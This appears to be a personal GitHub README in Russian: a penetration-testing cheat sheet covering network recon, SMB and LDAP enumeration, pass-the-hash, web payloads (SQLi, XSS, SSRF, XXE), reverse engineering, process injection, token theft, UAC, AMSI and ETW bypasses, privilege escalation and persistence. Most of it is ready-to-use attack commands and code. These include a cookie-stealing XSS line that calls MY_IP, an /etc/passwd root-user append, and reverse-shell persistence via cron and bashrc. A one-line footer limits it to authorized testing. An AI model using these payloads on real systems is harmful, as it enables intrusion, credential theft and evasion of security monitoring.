<div align="center">

<img src="https://capsule-render.vercel.app/api?type=waving&color=0:0d1117,50:1a1b26,100:58a6ff&height=120&section=header" width="100%" />



</div>

---

собираю сюда всё что реально юзаю на практике, чтоб не гуглить каждый раз одно и то же. если забыл синтаксис или технику — открыл и вспомнил

---

## сетевой пентест

### разведка

начинаю всегда с nmap, сначала быстрый скан потом если надо фулл

```bash
nmap -sC -sV -oN scan.txt 10.10.10.1
```

если надо все порты — добавляю `-p-` но это долго, поэтому ускоряю:

```bash
nmap -p- -T4 --min-rate 5000 10.10.10.1
```

masscan быстрее для больших диапазонов но менее точный, потом всё равно nmap по найденным портам добиваю:

```bash
masscan -p1-65535 10.10.10.1 --rate=1000 -oL mass.txt
```

udp не забывать, там бывает snmp, dns, tftp:

```bash
nmap -sU --top-ports 200 -T4 10.10.10.1
```

nse скрипты которые часто юзаю:

```bash
nmap --script=vuln 10.10.10.1
nmap --script=smb-enum-shares,smb-enum-users 10.10.10.1
nmap --script=http-enum 10.10.10.1
```

### перечисление сервисов

**smb** — если 445 открыт первым делом проверяю анонимный доступ:

```bash
smbclient -L //10.10.10.1 -N
crackmapexec smb 10.10.10.1 --shares -u '' -p ''
enum4linux -a 10.10.10.1
```

подключиться к шаре:
```bash
smbclient //10.10.10.1/share -U user%pass
```

**ldap** — если домен, через ldapsearch достаю пользователей:

```bash
ldapsearch -x -H ldap://10.10.10.1 -b "dc=domain,dc=local" "(objectClass=user)" sAMAccountName
```

**dns** — zone transfer попробовать всегда стоит:
```bash
dig axfr @10.10.10.1 domain.local
```

**snmp** — если 161 udp открыт:
```bash
onesixtyone -c /usr/share/seclists/Discovery/SNMP/common-snmp-community-strings.txt 10.10.10.1
snmpwalk -v2c -c public 10.10.10.1
```

### lateral movement

pass-the-hash когда есть ntlm но нет пароля:

```bash
crackmapexec smb 10.10.10.0/24 -u admin -H <HASH>
psexec.py domain/admin@10.10.10.1 -hashes :HASH
```

winrm если порт 5985 открыт:
```bash
evil-winrm -i 10.10.10.1 -u admin -p password
evil-winrm -i 10.10.10.1 -u admin -H HASH
```

pivoting через ssh — socks прокси:
```bash
ssh -D 9050 user@10.10.10.1
proxychains nmap -sT 172.16.0.0/24
```

---

## web

### sqli

union-based — сначала определить количество колонок:

```
' ORDER BY 1-- 
' ORDER BY 2--
...пока не будет ошибка

' UNION SELECT 1,2,3--
' UNION SELECT null,table_name,null FROM information_schema.tables--
' UNION SELECT null,username,password FROM users--
```

blind boolean — когда не видно вывод, определяю по разнице в ответе:
```
' AND 1=1--    (нормальная страница)
' AND 1=2--    (другая страница или ошибка)
' AND (SELECT SUBSTRING(username,1,1) FROM users LIMIT 1)='a'--
```

blind time-based — когда вообще разницы нет:
```
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
```

sqlmap когда лень руками:
```bash
sqlmap -u "http://target.com/page?id=1" --dbs
sqlmap -u "http://target.com/page?id=1" -D db -T users --dump
sqlmap -u "http://target.com/page?id=1" --os-shell
```

### xss

reflected — базовые пейлоады:
```html
<script>alert(1)</script>
"><img src=x onerror=alert(1)>
<svg/onload=alert(1)>
```

кража куки через stored:
```html
<script>new Image().src='http://MY_IP/steal?c='+document.cookie</script>
```

если фильтры — обходы:
```html
<img src=x onerror=alert`1`>
<details open ontoggle=alert(1)>
<svg><animate onbegin=alert(1) attributeName=x dur=1s>
```

dom-based — ищу где source попадает в sink:
- source: `location.hash`, `document.referrer`, `window.name`
- sink: `innerHTML`, `document.write`, `eval`

### ssrf

базовый:
```
http://target.com/fetch?url=http://127.0.0.1/admin
```

cloud metadata (aws):
```
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

обходы фильтров:
```
http://0x7f000001/         # hex
http://2130706433/         # decimal
http://127.1/              # short
http://[::1]/              # ipv6
```

### xxe

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<data>&xxe;</data>
```

### jwt

none algorithm — менять alg на "none" и убирать подпись

brute secret:
```bash
hashcat -a 0 -m 16500 jwt.txt wordlist.txt
```

key confusion — если RS256, попробовать подписать HS256 публичным ключом

### waf bypass

```
# case mixing
sElEcT, UnIoN

# url encoding
%27%20OR%201%3D1--

# double encoding  
%2527 → %27 → '

# inline comments (mysql)
UN/**/ION SEL/**/ECT 1,2,3
```

---

## reverse engineering

### статический анализ

первое что делаю — strings и imports, сразу видно много чего:

```bash
strings -n 6 sample.exe
strings -e l sample.exe       # utf-16
floss sample.exe              # деобфускация строк
```

проверить entropy по секциям — если > 7.0 значит packed/encrypted:
```bash
rabin2 -S sample.exe
```

хеши для virustotal:
```bash
sha256sum sample.exe
```

### динамический анализ

**x64dbg** — ставлю бряки на интересные api:

```
bp VirtualAlloc
bp VirtualProtect
bp CreateFileW
bp WriteFile
bp CreateRemoteThread
bp WinExec
```

типичный сценарий: VirtualAlloc возвращает адрес → туда расшифровывается payload → bp на этот адрес → дампить

для .net файлов юзаю dnSpy — можно прям декомпилить и дебажить

**что мониторить через api monitor / procmon:**

- `CreateFile` / `WriteFile` — дропает файлы
- `RegSetValue` — пишет в реестр (персистенция)
- `VirtualAlloc` / `VirtualProtect` — шеллкод в памяти
- `CreateProcess` / `CreateRemoteThread` — инъекция
- `InternetOpen` / `HttpSendRequest` — c2 связь

### anti-debug обход

| что | обход |
|-----|-------|
| `IsDebuggerPresent` | патчить PEB.BeingDebugged или nop call |
| `NtQueryInformationProcess` | ScyllaHide |
| `rdtsc` timing | step over а не step into |
| TLS Callbacks | бряк на tls до main |
| Self-modifying code | трейсить до расшифровки |

scyllahide решает 90% anti-debug техник, ставить обязательно

### unpacking

upx — самый простой:
```bash
upx -d packed.exe -o unpacked.exe
```

ручной unpack любого пакера:
1. запустить в x64dbg
2. бряк на `VirtualProtect` (ловим момент когда RWX → RX)
3. когда сработает — рядом OEP
4. scylla → IAT autosearch → dump → fix dump

---

## windows internals

### process injection

классическая dll injection:

```c
HANDLE hp = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
LPVOID addr = VirtualAllocEx(hp, NULL, sizeof(dllPath), MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE);
WriteProcessMemory(hp, addr, dllPath, sizeof(dllPath), NULL);
CreateRemoteThread(hp, NULL, 0, (LPTHREAD_START_ROUTINE)LoadLibraryA, addr, 0, NULL);
```

process hollowing — вкратце:

```
CreateProcess(SUSPENDED) → NtUnmapViewOfSection → VirtualAllocEx → WriteProcessMemory → SetThreadContext → ResumeThread
```

методы выполнения шеллкода и уровень детекта:

| метод | детект |
|-------|--------|
| VirtualAlloc + CreateThread | высокий |
| NtAllocateVirtualMemory + NtCreateThreadEx (syscall) | низкий |
| QueueUserAPC | средний |
| ConvertThreadToFiber + CreateFiber | низкий |
| EnumFonts / EnumWindows callback | низкий |
| NtCreateSection + NtMapViewOfSection | низкий |

### token manipulation

```powershell
whoami /priv
```

ключевые привилегии:
- `SeDebugPrivilege` — доступ к любому процессу
- `SeImpersonatePrivilege` — potato атаки
- `SeBackupPrivilege` — чтение любых файлов

token theft:
```c
OpenProcessToken(hProcess, TOKEN_DUPLICATE, &hToken);
DuplicateTokenEx(hToken, MAXIMUM_ALLOWED, NULL, SecurityImpersonation, TokenPrimary, &hNewToken);
CreateProcessWithTokenW(hNewToken, 0, L"cmd.exe", ...);
```

### uac bypass

fodhelper (win10/11):
```powershell
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd.exe"
New-ItemProperty -Path "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value ""
Start-Process fodhelper.exe
# потом почистить
Remove-Item "HKCU:\Software\Classes\ms-settings\" -Recurse -Force
```

### amsi bypass

```powershell
$a=[Ref].Assembly.GetTypes()|?{$_.Name -like "*iUtils"};$b=$a.GetFields('NonPublic,Static')|?{$_.Name -like "*Context"};$b.SetValue($null,[IntPtr]::Zero)
```

### etw bypass

```c
void* addr = GetProcAddress(GetModuleHandle("ntdll"), "EtwEventWrite");
DWORD old;
VirtualProtect(addr, 1, PAGE_EXECUTE_READWRITE, &old);
*(char*)addr = 0xC3; // ret
VirtualProtect(addr, 1, old, &old);
```

---

## privesc

### linux

```bash
# автоматом
linpeas.sh

# suid
find / -perm -4000 -type f 2>/dev/null
# каждый бинарник чекать на gtfobins.github.io

# capabilities
getcap -r / 2>/dev/null

# cron
cat /etc/crontab
# если скрипт writable — подменить

# writable /etc/passwd
echo 'hacker:$(openssl passwd pass):0:0::/root:/bin/bash' >> /etc/passwd
```

### windows

```powershell
# автоматом
winPEAS.exe

# unquoted service path
wmic service get name,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows"

# weak service permissions
accesschk.exe -uwcqv "Everyone" *
sc config vuln_svc binpath= "C:\shell.exe"
sc start vuln_svc

# AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
# если 1 — msfvenom msi payload

# SeImpersonatePrivilege
PrintSpoofer.exe -i -c cmd
GodPotato.exe -cmd "cmd /c whoami"
```

---

## persistence

### windows

| метод | где | палится |
|-------|-----|---------|
| Run key | `HKCU\...\CurrentVersion\Run` | да |
| Scheduled Task | `schtasks /create /sc onlogon` | средне |
| WMI Event | wmi subscription | нет |
| DLL Hijacking | подложить dll раньше в PATH | нет |
| Service | `sc create` | средне |
| COM Hijack | подмена CLSID | нет |

### linux

```bash
# cron
echo "* * * * * /tmp/rev.sh" | crontab -

# bashrc
echo '/tmp/rev.sh &' >> ~/.bashrc

# ssh key
echo "ssh-rsa AAAA..." >> ~/.ssh/authorized_keys

# systemd
# создать .service в /etc/systemd/system/ и systemctl enable
```

---

<div align="center">

*для авторизованного тестирования*

</div>

<img src="https://capsule-render.vercel.app/api?type=waving&color=0:58a6ff,100:0d1117&height=80&section=footer" width="100%" />
